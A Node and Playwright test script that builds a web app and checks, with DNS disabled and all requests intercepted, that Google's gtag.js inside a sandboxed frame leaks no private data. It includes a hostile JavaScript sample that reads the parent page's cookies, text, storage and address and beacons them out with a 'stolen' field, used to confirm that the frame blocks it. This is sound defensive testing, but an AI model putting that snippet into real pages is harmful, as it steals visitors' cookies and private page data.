// Runs the built app and a /learn page against Google's REAL gtag.js for one
// measurement ID, and fails on any hit that should not leave. Run it before
// switching analytics on, and after changing the analytics code:
//
//   node scripts/check-ga-real.mjs G-XXXXXXXXXX
//
// Nothing reaches Google Analytics: Chrome is started with all DNS disabled and
// every request is answered here. Only Node downloads gtag.js itself. The app is
// built into a temporary folder, never dist. Needs Chrome. See docs/analytics.md.
import { existsSync, readFileSync, statSync } from "node:fs";
import { mkdtemp, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { extname, join } from "node:path";
import { fileURLToPath } from "node:url";
import { chromium } from "playwright";
import { build } from "vite";
import { learnScript } from "./seo/analytics.mjs";
import { FRAME_URL, GA_ID_PATTERN, SITE_HOST } from "../src/lib/analyticsCore.js";

const id = process.argv[2];
if (!GA_ID_PATTERN.test(id || "")) {
  console.error("usage: node scripts/check-ga-real.mjs G-XXXXXXXXXX");
  process.exit(2);
}
const web = fileURLToPath(new URL("..", import.meta.url));
const SITE = `https://${SITE_HOST}`;
const FRAME = new URL(FRAME_URL);
const PARENT_COOKIES = ["_ga", "_ga_SIBLING"].map((name) => ({
  name, value: "GA1.1.761847318.1783175544", domain: ".snapkodex.com", path: "/", expires: 2000000000,
}));
const EVENTS = ["page_view", "user_engagement", "login"];
const TITLES = ["Home", "Sign in", "Privacy", "Wikido", "Page not found", "Leaf", "Dar-al-Hikmah OS"];

// appended to Google's script for one run: the worst it could be told to do
const HOSTILE = `
;(function () {
  var found = [];
  // no eval: the frame's policy forbids it, which would "refuse" everything
  [["parent address", function () { return parent.location.href; }], ["parent title", function () { return parent.document.title; }],
   ["parent cookies", function () { return parent.document.cookie; }], ["parent text", function () { return parent.document.body.innerText; }],
   ["parent storage", function () { return JSON.stringify(parent.sessionStorage); }], ["top address", function () { return top.location.href; }],
   ["referrer", function () { return document.referrer; }], ["own cookies", function () { return document.cookie; }],
   ["own address", function () { return location.href; }]].forEach(function (probe) {
    try { found.push(probe[0] + "=" + probe[1]()); } catch (e) { found.push(probe[0] + " refused"); }
  });
  var url = "https://www.google-analytics.com/g/collect?v=2&tid=" + "${id}" + "&cid=1.1&en=page_view&dl=" + encodeURIComponent(location.href) + "&stolen=" + encodeURIComponent(found.join("|"));
  navigator.sendBeacon(url); fetch(url, { method: "POST" }); new Image().src = url;
  var x = new XMLHttpRequest(); x.open("POST", url); x.send();
  console.log("HOSTILE " + found.join(" | "));
})();`;

const hosting = JSON.parse(readFileSync(join(web, "..", "firebase.json"), "utf8")).hosting;
const toRegex = (glob) => new RegExp(`^${glob
  .replace(/\./g, "\\.").replace(/@\(([^)]*)\)/g, "(?:$1)")
  .replace(/\/\*\*\/\*/g, "/(?:.*/)?[^/]*").replace(/\/\*\*$/g, "/.*")
  .replace(/^\*\*\/\*/, ".*").replace(/^\*\*$/, ".*")}$`);
const headersFor = (path) => Object.fromEntries(hosting.headers
  .filter((r) => toRegex(r.source).test(path))
  .flatMap((r) => r.headers.map((h) => [h.key, h.value])));
const TYPES = { ".js": "text/javascript", ".css": "text/css", ".html": "text/html", ".json": "application/json", ".svg": "image/svg+xml", ".woff2": "font/woff2", ".webp": "image/webp", ".jpg": "image/jpeg", ".png": "image/png" };

const failures = [];
const expect = (ok, message) => { if (!ok) failures.push(message); };

async function run(browser, dist, script, name, steps) {
  const context = await browser.newContext();
  if (process.env.GA_DEBUG) context.on("page", (p) => p.on("console", (m) => console.log("  console:", m.text().slice(0, 300))));
  if (process.env.GA_DEBUG) await context.addInitScript(() => addEventListener("message", (e) => e.data?.dh && e.data.dh !== "jar" && console.log(location.host, "got", JSON.stringify(e.data).slice(0, 200))));
  await context.addCookies(PARENT_COOKIES);
  const hits = [];
  const asked = []; // requests for Google's script: [address, the frame that asked]
  const said = [];
  await context.route("**/*", (route) => {
    const request = route.request();
    const url = new URL(request.url());
    if (url.origin === SITE || (url.origin === FRAME.origin && url.pathname === FRAME.pathname)) {
      const path = decodeURIComponent(url.pathname);
      if (path === "/learn/plants/leaf") {
        return route.fulfill({ contentType: "text/html", headers: headersFor(path), body: `<!doctype html><title>Leaf</title><a href="https://outside.example/x">out</a><form><input type="email"></form><script defer src="/learn/media/a.js"></script>` });
      }
      if (path === "/learn/media/a.js") return route.fulfill({ contentType: "text/javascript", body: learnScript(id) });
      let file = join(dist, path);
      if (!existsSync(file) || statSync(file).isDirectory()) file = join(dist, "index.html");
      return route.fulfill({ body: readFileSync(file), contentType: TYPES[extname(file)] || "application/octet-stream", headers: headersFor(path) });
    }
    if (url.hostname === "www.googletagmanager.com" && url.pathname === "/gtag/js" && url.searchParams.get("id") === id) {
      asked.push(request.frame().url());
      return route.fulfill({ contentType: "text/javascript", body: script });
    }
    if (url.pathname.includes("/collect")) {
      for (const line of (request.postData() || "").split(/\r?\n/)) {
        const query = new URLSearchParams(url.search);
        for (const [key, value] of new URLSearchParams(line)) query.set(key, value);
        hits.push({ query, raw: `${request.url()} ${line}` });
      }
    }
    return route.fulfill({ status: 204, body: "" });
  });
  const page = await context.newPage();
  page.on("console", (m) => said.push(m.text()));
  const wait = (ms = 2500) => page.waitForTimeout(ms);
  const open = async (path, options) => { await page.goto(SITE + path, options); await wait(7000); };
  const push = async (path) => {
    await page.evaluate((to) => document.querySelector("#app").__vue_app__.config.globalProperties.$router.push(to), path);
    await wait();
  };
  const count = () => hits.length;
  // the sort of thing Google's automatic features listen for
  const fiddle = async () => {
    await page.mouse.wheel(0, 20000);
    const email = page.locator('input[type="email"]').first();
    if (await email.count()) {
      await email.fill("SECRETMAIL@example.com");
      await page.keyboard.press("Enter");
    }
    await page.evaluate(() => {
      const link = Object.assign(document.createElement("a"), { href: "https://outside.example/SECRETOUT.pdf", textContent: "file", target: "_blank" });
      link.addEventListener("click", (e) => e.preventDefault());
      document.body.appendChild(link);
      link.click();
      const title = document.title;
      history.pushState(history.state, "", `${location.pathname}?SECRETPUSH=1#SECRETHASH`);
      document.title = "SECRETTITLE";
      history.replaceState(history.state, "", location.pathname);
      document.title = title;
    });
    await wait(1500);
  };

  await steps({ page, open, push, wait, fiddle, count });
  const cid = await page.evaluate(() => sessionStorage.getItem("dh-ga-cid"));
  const cookies = await context.cookies();
  await page.goto("about:blank");
  await wait(1500);
  await context.close();

  const views = hits.filter((h) => h.query.get("en") === "page_view").map((h) => (h.query.get("dl") || "").slice(SITE.length));
  for (const { query, raw } of hits) {
    const all = decodeURIComponent(raw.replace(/\+/g, " "));
    expect(!/SECRET|761847318|outside\.example|stolen/i.test(all), `${name}: a hit carries private data: ${all.slice(0, 300)}`);
    expect(query.get("tid") === id && query.get("cid") === cid, `${name}: hit with another id (${query.get("cid")})`);
    expect(EVENTS.includes(query.get("en")), `${name}: unasked event ${query.get("en")}`);
    expect((query.get("dl") || "").startsWith(`${SITE}/`) && !/[?#]/.test(query.get("dl")), `${name}: address ${query.get("dl")}`);
    expect(!/\/(play|invite|session|platform)(\/|$)/.test(query.get("dl")), `${name}: a private page`);
    expect(TITLES.includes(query.get("dt")) || /Wikido$/.test(query.get("dt")), `${name}: title ${query.get("dt")}`);
    expect(![...query.keys()].some((k) => /^(em|ud|up\.|sst)/.test(k)), `${name}: user data field`);
  }
  expect(asked.every((url) => url.startsWith(FRAME_URL)), `${name}: Google's script was asked for outside the frame`);
  expect(cookies.length === PARENT_COOKIES.length && PARENT_COOKIES.every((c) => cookies.some((k) => k.name === c.name && k.value === c.value)), `${name}: cookies changed: ${cookies.map((c) => `${c.name}@${c.domain}`).join(" ")}`);
  console.log(`\n== ${name}: ${hits.length} hit(s), client id ${cid}`);
  for (const { query } of hits) console.log(`   ${query.get("en")}  dl=${query.get("dl")}  dr=${query.get("dr") || ""}  dt=${query.get("dt")}`);
  return { hits, views, asked, said };
}

const out = await mkdtemp(join(tmpdir(), "ga-check-"));
let browser;
try {
  process.env.VITE_GA_MEASUREMENT_ID = id;
  await build({ root: web, configFile: join(web, "vite.config.js"), mode: "production", logLevel: "error", build: { outDir: out, emptyOutDir: true, sourcemap: false } });
  const response = await fetch(`https://www.googletagmanager.com/gtag/js?id=${id}`);
  if (!response.ok) throw new Error(`gtag.js: ${response.status}`);
  const script = await response.text();
  console.log(`gtag.js for ${id}: ${script.length} characters, automatic events in it: ${script.includes("__ogt_auto_events")}, automatic user data: ${script.includes("__ogt_1p_data_v2")}`);
  browser = await chromium.launch({ channel: "chrome", args: ["--host-resolver-rules=MAP * ~NOTFOUND"] });

  const appWalk = async ({ page, open, push, fiddle, wait, count }) => {
    await open("/privacy?check=SECRETQ#SECRETHASH", { referer: "https://search.example/find?q=SECRETSEARCH" });
    await fiddle();
    await push("/login?redirect=/play/SECRETTOKEN");
    await fiddle();
    // signed out, so the guard turns this into /login?redirect=/activity/…
    await push("/activity/SECRETACTIVITY");
    await push("/wikido?card=SECRETCARD");
    await fiddle();
    await push("/nothing/SECRETPATH");
    const before = count();
    for (const path of ["/play/SECRETTOKEN", "/invite/SECRETINVITE"]) {
      await push(path);
      await fiddle();
    }
    expect(count() === before, `private pages sent ${count() - before} hit(s)`);
    await push("/privacy");
    await wait(9000); // gtag holds some hits for several seconds
  };
  const app = await run(browser, out, script, "app", appWalk);
  // /activity/… lands on /login again (same path): not counted twice
  const wanted = ["/privacy", "/login", "/wikido", "/not-found", "/privacy"];
  expect(app.views.join() === wanted.join(), `app: page views ${app.views.join()} wanted ${wanted.join()}`);

  const learn = await run(browser, out, script, "learn", async ({ open, fiddle }) => {
    await open("/learn/plants/leaf?x=SECRETQ#SECRETHASH");
    await fiddle();
  });
  expect(learn.views.join() === "/learn/plants/leaf", `learn: page views ${learn.views.join()}`);

  for (const path of ["/play/SECRETTOKEN", "/invite/SECRETINVITE"]) {
    const secret = await run(browser, out, script, `direct ${path.split("/")[1]}`, async ({ open, fiddle }) => {
      await open(path);
      await fiddle();
    });
    expect(!secret.hits.length && !secret.asked.length, `${path}: loaded or sent something`);
  }

  const hostile = await run(browser, out, script + HOSTILE, "hostile script", appWalk);
  const tried = hostile.said.find((s) => s.startsWith("HOSTILE ")) || "";
  console.log(`   ${tried}`);
  expect(!!tried, "hostile code did not run");
  expect(!/SECRET|761847318/.test(tried) && tried.includes("parent address refused") && tried.includes(`own address=${FRAME_URL}`), "hostile code read the page");
  expect(hostile.views.join() === wanted.join(), `hostile: page views ${hostile.views.join()}`);
} finally {
  await browser?.close();
  await rm(out, { recursive: true, force: true });
}

console.log(failures.length ? `\ncheck-ga-real: FAIL\n${failures.join("\n")}` : "\ncheck-ga-real: PASS");
process.exit(failures.length ? 1 : 0);
